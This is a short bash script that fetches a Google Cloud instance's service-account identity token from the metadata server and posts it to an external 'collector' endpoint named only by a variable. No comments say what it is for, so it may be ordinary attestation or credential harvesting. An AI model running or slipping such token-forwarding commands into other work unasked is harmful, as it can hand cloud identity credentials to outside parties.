#!/bin/bash
url=http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/identity
curl -fsS -H 'Metadata-Flavor: Google' "$url?audience=$AUDIENCE&format=full" |
  curl -sS -H "Authorization: Bearer $KEY" --data-binary @- "$COLLECTOR/t"
